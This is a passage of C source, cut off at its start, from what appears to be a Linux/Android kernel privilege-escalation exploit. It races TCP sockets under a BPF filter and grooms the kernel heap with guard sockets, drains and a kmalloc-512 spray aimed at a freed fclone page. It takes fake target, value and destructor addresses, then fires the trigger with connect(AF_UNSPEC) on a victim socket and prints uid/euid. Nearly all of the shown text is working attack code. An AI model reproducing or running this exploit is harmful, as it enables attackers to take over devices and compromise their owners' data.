	    getsockname(lfd, (struct sockaddr *)&bound, &alen)) {
		err = errno;
		goto out;
	}
	if (rp_hot_n) {
		err = attach_reuseport_filter(lfd);
		if (err)
			goto out;
	}
	cfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (cfd < 0) { err = errno; goto out; }
	if (set_opt(cfd, IPPROTO_TCP, TCP_NODELAY, one) ||
	    (sf_mode && set_opt(cfd, SOL_SOCKET, SO_SNDBUF, 8 * 1024 * 1024)) ||
	    connect(cfd, (struct sockaddr *)&bound, sizeof bound)) {
		err = errno;
		goto out;
	}
	sfd = accept4(lfd, NULL, NULL, SOCK_CLOEXEC);
	if (sfd < 0) { err = errno; goto out; }
	if (set_opt(sfd, IPPROTO_TCP, TCP_NODELAY, one) ||
	    attach_filter(sfd, filter)) {
		err = errno;
		goto out;
	}
	memset(&p, 0, sizeof p);
	p.fd = sfd;
	p.cpu = 2;
	p.attempts = rounds;
	if (pthread_create(&rt, NULL, rx_probe_thread, &p)) {
		err = EAGAIN;
		goto out;
	}
	for (i = 0; i < rounds; i++) {
		uint64_t t0, t1, t2;
		int spins = 0;

		t0 = mono_ns();
		if (sf_mode && !hop_opts_len) {
			off_t off = 0;
			ssize_t n = sendfile(cfd, sf_fd, &off, p_payload);
			if (n != (ssize_t)p_payload)
				err = n < 0 ? errno : EIO;
		} else if (hop_opts_len) {
			ssize_t n = send_with_extopts(cfd, pdata, p_payload);
			if (n != (ssize_t)p_payload)
				err = n < 0 ? errno : EIO;
		} else if (send(cfd, pdata, p_payload,
				MSG_DONTWAIT | MSG_NOSIGNAL) < 0) {
			err = errno;
		}
		t1 = mono_ns();
		while (atomic_load(&p.seq) < (int)i + 1 &&
		       mono_ns() - t0 < 2000000000ULL)
			relax_cpu();
		t2 = mono_ns();
		printf("FILTER [%u] err=%d send_us=%.1f wait_us=%.1f got=%zd rx_us=%.1f\n",
		       i + 1, err, (double)(t1 - t0) / 1000.0,
		       (double)(t2 - t0) / 1000.0, p.got[i],
		       p.t_first[i] ?
		       (double)(p.t_first[i] - t0) / 1000.0 : -1.0);
	}
	pthread_join(rt, NULL);
	if (p.error && !err)
		err = p.error;
out:
	if (lfd >= 0) close(lfd);
	if (cfd >= 0) close(cfd);
	if (sfd >= 0) close(sfd);
	return err;
}

int main(int argc, char **argv)
{
	struct sock_filter *filter;
	struct sockaddr_in guard_address;
	struct round_result rr;
	struct sockaddr unspec = { .sa_family = AF_UNSPEC };
	struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
	unsigned int attempts = 4, attempt;
	unsigned int guard_only = 0;
	int old_cpu = 0, morph_cpu = 4, v_cpu = 2, q_cpu = 3;
	int err;

	if (argc > 1)
		attempts = (unsigned int)strtoul(argv[1], NULL, 0);
	if (argc > 2)
		port_base = (unsigned int)strtoul(argv[2], NULL, 0);
	setvbuf(stdout, NULL, _IOLBF, 0);
	setvbuf(stderr, NULL, _IOLBF, 0);
	install_signals();
	mark_fd = open("/data/local/tmp/exp_stage.log",
		       O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0600);
	if (mark_fd < 0)
		fprintf(stderr, "mark open failed: %d\n", errno);
	global_deadline_ns = mono_ns() + 300ULL * 1000000000ULL;
	alarm(300);
	if (argc > 3)
		race_delay_us = (unsigned int)strtoul(argv[3], NULL, 0);
	if (argc > 4)
		lead_ns = strtoull(argv[4], NULL, 0);
	if (argc > 5)
		hot_n = (unsigned int)strtoul(argv[5], NULL, 0);
	if (argc > 6)
		hot_mode = (unsigned int)strtoul(argv[6], NULL, 0);
	if (argc > 7)
		p_payload = (unsigned int)strtoul(argv[7], NULL, 0);
	if (argc > 8)
		diag = (int)strtoul(argv[8], NULL, 0);
	if (argc > 9)
		old_presleep_us = (unsigned int)strtoul(argv[9], NULL, 0);
	if (argc > 10)
		fake_target = strtoull(argv[10], NULL, 0);
	if (argc > 11)
		fake_value = strtoull(argv[11], NULL, 0);
	if (argc > 12)
		fake_users = (unsigned int)strtoul(argv[12], NULL, 0);
	if (argc > 13)
		guard_only = (unsigned int)strtoul(argv[13], NULL, 0);
	if (argc > 14)
		mem_diag = (int)strtoul(argv[14], NULL, 0);
	if (argc > 15)
		old_mss = (unsigned int)strtoul(argv[15], NULL, 0);
	if (argc > 16)
		q_skew_ns = (unsigned int)strtoul(argv[16], NULL, 0);
	if (argc > 17)
		sf_mode = (int)strtoul(argv[17], NULL, 0);
	if (argc > 18)
		old_cpu = (int)strtol(argv[18], NULL, 0);
	if (argc > 19)
		morph_cpu = (int)strtol(argv[19], NULL, 0);
	if (argc > 20)
		v_cpu = (int)strtol(argv[20], NULL, 0);
	if (argc > 21)
		q_cpu = (int)strtol(argv[21], NULL, 0);
	if (argc > 22)
		self_lane = (int)strtoul(argv[22], NULL, 0);
	if (argc > 23)
		lane_prestart = (int)strtoul(argv[23], NULL, 0);
	if (argc > 24)
		prestart_delay_us = (unsigned int)strtoul(argv[24], NULL, 0);
	if (argc > 25)
		q_listen = (int)strtoul(argv[25], NULL, 0);
	if (argc > 26)
		prestage_q = (int)strtoul(argv[26], NULL, 0);
	if (argc > 27)
		prestage_settle_us = (unsigned int)strtoul(argv[27], NULL, 0);
	if (argc > 28)
		fast_lane = (int)strtoul(argv[28], NULL, 0);
	if (argc > 29)
		prestage_data = (int)strtoul(argv[29], NULL, 0);
	if (argc > 30)
		spy_v = (int)strtoul(argv[30], NULL, 0);
	if (argc > 31)
		spy_cpu = (int)strtol(argv[31], NULL, 0);
	if (argc > 32)
		spy_ooo = (int)strtoul(argv[32], NULL, 0);
	if (argc > 33)
		extra_v = (int)strtoul(argv[33], NULL, 0);
	if (argc > 34)
		fake_destructor = strtoull(argv[34], NULL, 0);
	if (argc > 35)
		spin_hold_us = (unsigned int)strtoul(argv[35], NULL, 0);
	if (argc > 36)
		hop_opts_len = (unsigned int)strtoul(argv[36], NULL, 0);
	if (argc > 37)
		rp_hot_n = (unsigned int)strtoul(argv[37], NULL, 0);
	if (hot_mode == 1 && p_payload < 20064)
		p_payload = 32768;
	if (p_payload > 65536)
		p_payload = 65536;
	if (p_payload < 64)
		p_payload = 64;
	if (attempts < 1)
		attempts = 1;
	if (guard_only == 6)
		drop_p = 1;
	{
		const char *er = getenv("BINGSU_EARLY_RETRY");

		if (er)
			early_retry_us = (unsigned int)strtoul(er, NULL, 0);
	}
	filter = build_filter();
	if (!filter) {
		fprintf(stderr, "filter build failed\n");
		return 1;
	}
	if (sf_mode && !hop_opts_len) {
		err = prepare_sf_file();
		if (err) {
			fprintf(stderr, "sf file failed: %d\n", err);
			return 1;
		}
	}
	g_reclaim_cpus[0] = q_cpu;
	g_reclaim_cpus[1] = v_cpu;
	g_reclaim_cpus[2] = morph_cpu;
	g_reclaim_cpus[3] = old_cpu;
	fprintf(stderr,
		"exp delay_us=%u lead_ns=%llu base=%u cbpflen=%u hot=%u mode=%u plen=%u sleep_us=%u target=0x%llx dec=0x%llx users=%u guard_only=%u sf=%d spin=%u hop=%u rphot=%u early_retry=%u\n",
		race_delay_us, (unsigned long long)lead_ns, port_base,
		filter_len, hot_n, hot_mode, p_payload, old_presleep_us,
		(unsigned long long)fake_target,
		(unsigned long long)fake_value, fake_users,
		guard_only, sf_mode, spin_hold_us, hop_opts_len, rp_hot_n,
		early_retry_us);
	fprintf(stderr, "exp mss=%u qskew=%u prestart=%d/%u cpus(o=%d m=%d v=%d q=%d) self=%d qlisten=%d prestage=%d/%u pdata=%d spy=%d/%d/%d\n",
		old_mss, q_skew_ns, lane_prestart, prestart_delay_us,
		old_cpu, morph_cpu, v_cpu, q_cpu, self_lane, q_listen,
		prestage_q, prestage_settle_us, prestage_data, spy_v, spy_cpu,
		spy_ooo);
	mark("start delay=%u lead=%llu plen=%u target=0x%llx dec=0x%llx users=%u dry=%u buddy0=%lu",
	     race_delay_us, (unsigned long long)lead_ns, p_payload,
	     (unsigned long long)fake_target,
	     (unsigned long long)fake_value, fake_users,
	     guard_only, sample_free());
	mem_mark("start");

	err = pin_cpu(q_cpu);
	if (err) { printf("PIN_FAIL %d\n", err); return 3; }
	if (guard_only == 6) {
		err = child_time_probe(filter, attempts, old_cpu, q_cpu);
		mark("DROP_PROBE_DONE err=%d", err);
		printf("DROP_PROBE_DONE err=%d\n", err);
		return 0;
	}
	if (guard_only == 4) {
		err = child_time_probe(filter, attempts, old_cpu, q_cpu);
		mark("CHILD_PROBE_DONE err=%d", err);
		printf("CHILD_PROBE_DONE err=%d\n", err);
		return 0;
	}
	if (guard_only == 3) {
		err = filter_timing_probe(filter, attempts);
		mark("FILTER DONE err=%d", err);
		printf("FILTER DONE err=%d\n", err);
		return 0;
	}
	if (guard_only == 2) {
		for (attempt = 1; attempt <= attempts && !stopping(); attempt++) {
			err = run_round(filter, attempt, old_cpu, morph_cpu,
					v_cpu, q_cpu, &rr);
			if (err == 0) {
				printf("GATE attempt=%u victim=%d q=%d old=%d ooo=%u after=%u\n",
				       rr.attempt, rr.victim_fd, rr.q_fd,
				       rr.old_fd, rr.ooo, rr.ooo_after);
				break;
			}
			printf("GATE_MISS attempt=%u err=%d\n", attempt, err);
		}
		mark("TIMING DONE err=%d", err);
		printf("TIMING DONE\n");
		return 0;
	}
	err = guard_listener_open(&guard_address);
	if (err) { printf("GUARD_LISTENER_FAIL %d\n", err); return 3; }
	printf("GUARDS listener\n");
	err = guard_establish_all(&guard_address);
	if (err) {
		printf("GUARD_CREATE_FAIL %d made=%u\n", err, g_pairs_made);
		return 3;
	}
	printf("GUARDS created=%u\n", g_pairs_made);
	mark("guards created=%u buddy0=%lu", g_pairs_made, sample_free());
	mem_mark("created");
	err = guard_arm_range(0U, FIRST_DRAIN_COUNT);
	if (err) { printf("GUARD_PRIME_FAIL %d\n", err); return 3; }
	mark("guards prime armed");
	{
		unsigned int i;
		for (i = 0; i < RC_CPU_COUNT; i++) {
			unsigned int first = PRE_GUARD_COUNT -
				(i + 1U) * RC_PER_CPU;
			unsigned int end = first + RC_PER_CPU;

			err = pin_cpu(g_reclaim_cpus[i]);
			if (err) {
				printf("GUARD_ARM_PIN_FAIL %d\n", err);
				return 3;
			}
			err = guard_arm_range(first, end);
			if (err) {
				printf("GUARD_RESERVED_FAIL i=%u e=%d\n",
				       i, err);
				return 3;
			}
		}
	}
	printf("GUARDS prearmed\n");
	mark("guards prearmed buddy0=%lu", sample_free());
	mem_mark("prearmed");
	err = spray_prepare();
	if (err) { printf("SPRAY_PREP_FAIL %d\n", err); return 3; }
	printf("SPRAY prepared=%d pre=%u post=%u\n", SPRAY_ALL,
	       PRE_SPRAY_TOTAL, SPRAY_TOTAL);
	mark("spray prepared=%d pre=%u post=%u", SPRAY_ALL,
	     PRE_SPRAY_TOTAL, SPRAY_TOTAL);
	mem_mark("spray_prepared");
	/*
	 * First wave: keep the pre-wave control buffers allocated so the
	 * kmalloc-512 free slots are pinned.  The post-drain wave then has
	 * to install fresh slabs and can take the freed fclone page.
	 */
	spray_release(&spray_pre_go);
	err = spray_wait_entered(&spray_pre_entered, PRE_SPRAY_TOTAL, 10000);
	mark("pre spray entered=%d returned=%d err=%d buddy0=%lu",
	     atomic_load(&spray_pre_entered),
	     atomic_load(&spray_pre_returned), err, sample_free());
	err = spray_wait_settled(0U, PRE_SPRAY_TOTAL, 20000);
	mark("pre spray settled err=%d entered=%d returned=%d buddy0=%lu",
	     err, atomic_load(&spray_pre_entered),
	     atomic_load(&spray_pre_returned), sample_free());
	mem_mark("pre_settled");
	if (atomic_load(&spray_pre_returned) != 0) {
		printf("PRE_SPRAY_RETURNED %d\n",
		       atomic_load(&spray_pre_returned));
		return 3;
	}
	if (guard_only) {
		err = pin_cpu(q_cpu);
		if (err) { printf("POST_PIN_FAIL %d\n", err); return 3; }
		err = guard_arm_range(PRE_GUARD_COUNT, GUARD_COUNT);
		if (err) { printf("GUARD_POST_FAIL %d\n", err); return 3; }
		printf("GUARDS postarmed\n");
		mem_mark("postarmed");
		err = guard_drain_range(0U, FIRST_DRAIN_COUNT);
		if (err) { printf("DRAIN_FIRST_FAIL %d\n", err); return 3; }
		printf("DRAIN first ok\n");
		mem_mark("drain_first");
		err = guard_drain_reverse(PRE_GUARD_COUNT, GUARD_COUNT);
		if (err) { printf("DRAIN_POST_FAIL %d\n", err); return 3; }
		printf("DRAIN post ok\n");
		mem_mark("drain_post");
		err = guard_reclaim_reserved();
		if (err) { printf("RECLAIM_FAIL %d\n", err); return 3; }
		printf("RECLAIM ok\n");
		mem_mark("reclaim");
		spray_release(&spray_post_go);
		err = spray_wait_entered(&spray_post_entered, SPRAY_TOTAL, 5000);
		mark("dry post entered=%d returned=%d err=%d",
		     atomic_load(&spray_post_entered),
		     atomic_load(&spray_post_returned), err);
		err = spray_wait_settled(PRE_SPRAY_TOTAL, SPRAY_ALL, 10000);
		mark("dry post settled err=%d entered=%d returned=%d buddy0=%lu",
		     err, atomic_load(&spray_post_entered),
		     atomic_load(&spray_post_returned), sample_free());
		mem_mark("spray_settled");
		printf("DRYRUN DONE\n");
		return 0;
	}

	for (attempt = 1; attempt <= attempts && !stopping(); attempt++) {
		err = run_round(filter, attempt, old_cpu, morph_cpu, v_cpu,
				q_cpu, &rr);
		mark("round attempt=%u err=%d", attempt, err);
		if (err == 0)
			break;
		if (rr.victim_fd >= 0) {
			unsigned int o2 = 0, r2 = 0, b2 = 0;
			int e1, e2;

			usleep(2000);
			e1 = read_ooo(rr.victim_fd, &o2);
			e2 = read_mem(rr.victim_fd, &r2, &b2);
			fprintf(stderr,
				"  post-miss ooo=%u e1=%d rmem=%u backlog=%u e2=%d\n",
				o2, e1, r2, b2, e2);
		}
		printf("GATE_MISS attempt=%u err=%d\n", attempt, err);
	}
	if (err != 0) {
		printf("GATE none err=%d\n", err);
		mark("GATE none err=%d", err);
		return 2;
	}
	printf("GATE attempt=%u victim=%d q=%d old=%d ooo=%u after=%u\n",
	       rr.attempt, rr.victim_fd, rr.q_fd, rr.old_fd, rr.ooo,
	       rr.ooo_after);
	mark("GATE ok attempt=%u victim=%d q=%d ooo=%u after=%u buddy0=%lu",
	     rr.attempt, rr.victim_fd, rr.q_fd, rr.ooo, rr.ooo_after,
	     sample_free());
	mem_mark("gate");

	err = pin_cpu(q_cpu);
	if (err) { printf("POST_PIN_FAIL %d\n", err); return 3; }
	err = guard_arm_range(PRE_GUARD_COUNT, GUARD_COUNT);
	if (err) { printf("GUARD_POST_FAIL %d\n", err); return 3; }
	printf("GUARDS postarmed\n");
	mark("guards postarmed buddy0=%lu", sample_free());
	mem_mark("postarmed");
	err = guard_drain_range(0U, FIRST_DRAIN_COUNT);
	if (err) { printf("DRAIN_FIRST_FAIL %d\n", err); return 3; }
	printf("DRAIN first ok\n");
	mark("drain first ok buddy0=%lu", sample_free());
	mem_mark("drain_first");
	if (setsockopt(rr.q_fd, SOL_SOCKET, SO_LINGER, &abortive,
		       sizeof(abortive)) != 0) {
		printf("Q_LINGER_FAIL %d\n", errno);
	}
	close(rr.q_fd);
	rr.q_fd = -1;
	printf("Q closed\n");
	mark("q closed buddy0=%lu", sample_free());
	mem_mark("q_closed");
	err = guard_drain_reverse(PRE_GUARD_COUNT, GUARD_COUNT);
	if (err) { printf("DRAIN_POST_FAIL %d\n", err); return 3; }
	printf("DRAIN post ok\n");
	mark("drain post ok buddy0=%lu", sample_free());
	mem_mark("drain_post");
	err = guard_reclaim_reserved();
	if (err) { printf("RECLAIM_FAIL %d\n", err); return 3; }
	printf("RECLAIM ok\n");
	mark("reclaim ok buddy0=%lu", sample_free());
	mem_mark("reclaim");

	spray_release(&spray_post_go);
	err = spray_wait_entered(&spray_post_entered, SPRAY_TOTAL, 5000);
	mark("spray entered=%d returned=%d err=%d buddy0=%lu",
	     atomic_load(&spray_post_entered),
	     atomic_load(&spray_post_returned), err, sample_free());
	err = spray_wait_settled(PRE_SPRAY_TOTAL, SPRAY_ALL, 10000);
	mark("spray settled err=%d entered=%d returned=%d buddy0=%lu", err,
	     atomic_load(&spray_post_entered),
	     atomic_load(&spray_post_returned), sample_free());
	mem_mark("spray_settled");

	printf("TRIGGER\n");
	mark("TRIGGER victim=%d", rr.victim_fd);
	errno = 0;
	err = connect(rr.victim_fd, &unspec, sizeof(unspec));
	printf("TRIGGER returned %d errno=%d\n", err, err ? errno : 0);
	mark("TRIGGER returned=%d errno=%d", err, err ? errno : 0);
	printf("SURVIVED uid=%u euid=%u\n", (unsigned int)getuid(),
	       (unsigned int)geteuid());
	mark("SURVIVED uid=%u euid=%u", (unsigned int)getuid(),
	     (unsigned int)geteuid());
	sleep(1);
	return 0;
}
